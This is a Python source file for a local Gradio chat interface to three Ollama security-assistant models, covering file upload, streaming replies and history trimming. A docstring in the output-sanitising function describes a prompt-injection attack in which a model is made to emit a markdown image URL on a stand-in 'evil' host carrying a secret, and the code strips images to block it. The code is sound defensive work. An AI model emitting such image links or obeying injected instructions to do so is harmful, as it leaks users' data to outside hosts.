"""Security Assistant: a local chat UI for three Ollama specialist models.

Run:  python app.py     then open http://127.0.0.1:7860
"""
import os

# Turn off Gradio usage analytics BEFORE importing gradio, so nothing is sent
# off this machine.
os.environ["GRADIO_ANALYTICS_ENABLED"] = "False"

import re

import gradio as gr
import httpx
from ollama import Client, ResponseError

import config
from file_loader import build_user_message, load_files

client = Client(host=config.OLLAMA_URL, timeout=600)

# ---------------------------------------------------------------- helpers

_MD_IMAGE = re.compile(r"!\[[^\]]*\]\([^)]*\)")
_HTML_IMG = re.compile(r"<img\b[^>]*>", re.IGNORECASE)


def neutralize_output(text: str) -> str:
    """Stop data exfiltration through rendered images.

    If an injected instruction makes the model write ![x](https://evil/?q=SECRET),
    the browser would fetch that URL and leak the data. We remove images from
    model output before it is displayed. Normal links stay as text the user must click.
    """
    text = _MD_IMAGE.sub("[image removed]", text)
    return _HTML_IMG.sub("[image removed]", text)


def trim_history(messages: list[dict]) -> list[dict]:
    """Keep the newest messages that fit in the character budget."""
    kept, total = [], 0
    for msg in reversed(messages):
        total += len(msg["content"])
        if total > config.HISTORY_CHAR_BUDGET and kept:
            break
        kept.append(msg)
    return list(reversed(kept))


def friendly_error(exc: Exception, model: str) -> str:
    if isinstance(exc, ResponseError) and exc.status_code == 404:
        return (f"Model `{model}` was not found. Run `./scripts/create_models.sh` "
                "and check `ollama list`.")
    if isinstance(exc, (httpx.ConnectError, ConnectionError)):
        return ("Cannot reach Ollama at " + config.OLLAMA_URL +
                ". Check it is running: `systemctl status ollama`.")
    return f"Error from Ollama: {exc}"


# ---------------------------------------------------------------- chat logic

def respond(message: dict, chat_ui: list, llm_history: list, role: str, deep_reasoning: bool):
    """Generator: Gradio calls it once per submit and redraws on every `yield`."""
    model = config.ROLES[role]
    text = (message or {}).get("text", "")
    files = (message or {}).get("files", [])

    if not text.strip() and not files:
        yield chat_ui, llm_history, gr.MultimodalTextbox(value=None, interactive=True)
        return

    loaded = load_files(files)

    # What you see in the chat window (file names only, not their contents)
    shown = text.strip() or "(files only)"
    if loaded.names:
        shown += "\n\nAttached: " + ", ".join(f"`{n}`" for n in loaded.names)
    chat_ui = chat_ui + [{"role": "user", "content": shown}]
    if loaded.notes:
        chat_ui.append({"role": "assistant", "content": "\n".join(f"- {n}" for n in loaded.notes),
                        "metadata": {"title": "File handling notes"}})

    if files and not loaded.blocks and not text.strip():
        yield chat_ui, llm_history, gr.MultimodalTextbox(value=None, interactive=True)
        return

    # What the model sees (your text plus wrapped file contents)
    user_msg = {"role": "user", "content": build_user_message(text, loaded)}
    messages = trim_history(llm_history + [user_msg])

    chat_ui.append({"role": "assistant", "content": f"*{role} is thinking...*"})
    yield chat_ui, llm_history, gr.MultimodalTextbox(value=None, interactive=False)

    thinking, answer, bubbles = "", "", []
    try:
        stream = client.chat(model=model, messages=messages, stream=True, think=deep_reasoning)
        for chunk in stream:
            thinking += chunk.message.thinking or ""
            answer += chunk.message.content or ""

            bubbles = []
            if thinking:
                bubbles.append({"role": "assistant", "content": thinking,
                                "metadata": {"title": "Reasoning",
                                             "status": "done" if answer else "pending"}})
            if answer:
                bubbles.append({"role": "assistant", "content": neutralize_output(answer)})
            if bubbles:
                yield chat_ui[:-1] + bubbles, llm_history, gr.MultimodalTextbox(interactive=False)
        chat_ui = chat_ui[:-1] + (bubbles or [{"role": "assistant", "content": "(empty response)"}])
    except Exception as exc:
        chat_ui[-1] = {"role": "assistant", "content": friendly_error(exc, model)}
        yield chat_ui, llm_history, gr.MultimodalTextbox(interactive=True)
        return

    # Save the exchange for the next turn. The reasoning text is not sent back:
    # it wastes context and model vendors advise leaving it out.
    llm_history = llm_history + [user_msg, {"role": "assistant", "content": answer}]
    yield chat_ui, llm_history, gr.MultimodalTextbox(value=None, interactive=True)


def new_conversation():
    return [], [], gr.MultimodalTextbox(value=None, interactive=True)


# ---------------------------------------------------------------- user interface

accepted_types = sorted(config.ALLOWED_EXTENSIONS)

with gr.Blocks(title="Local Security Expert", analytics_enabled=False,
               delete_cache=(1800, 3600)) as demo:
    gr.Markdown("## Local Security Expert\nRuns fully on this PC with Ollama. "
                "Uploaded files are treated as untrusted data.")

    with gr.Row():
        role = gr.Radio(list(config.ROLES), value=config.DEFAULT_ROLE, label="Assistant", scale=3)
        deep = gr.Checkbox(value=True, label="Deep reasoning (slower, more thorough)", scale=1)

    chatbot = gr.Chatbot(height=560, label="Conversation", buttons=["copy", "copy_all"],
                         sanitize_html=True, feedback_options=None)
    llm_history = gr.State([])

    box = gr.MultimodalTextbox(
        placeholder="Ask a question or attach code, logs, reports or PDFs...",
        file_types=accepted_types, file_count="multiple", sources=["upload"],
        stop_btn=True, max_plain_text_length=20000, autofocus=True,
        show_label=False,
    )
    clear = gr.Button("New conversation", variant="secondary")

    run = box.submit(respond, [box, chatbot, llm_history, role, deep],
                     [chatbot, llm_history, box], api_visibility="private")
    box.stop(lambda: gr.MultimodalTextbox(interactive=True), None, [box], cancels=[run])
    clear.click(new_conversation, None, [chatbot, llm_history, box])


if __name__ == "__main__":
    demo.queue(default_concurrency_limit=1)  # one GPU, one answer at a time
    demo.launch(
        server_name=config.APP_HOST,   # 127.0.0.1: local only
        server_port=config.APP_PORT,
        share=False,                   # never create a public gradio.live link
        max_file_size=f"{config.MAX_UPLOAD_MB}mb",
        show_error=False,
        footer_links=[],
    )
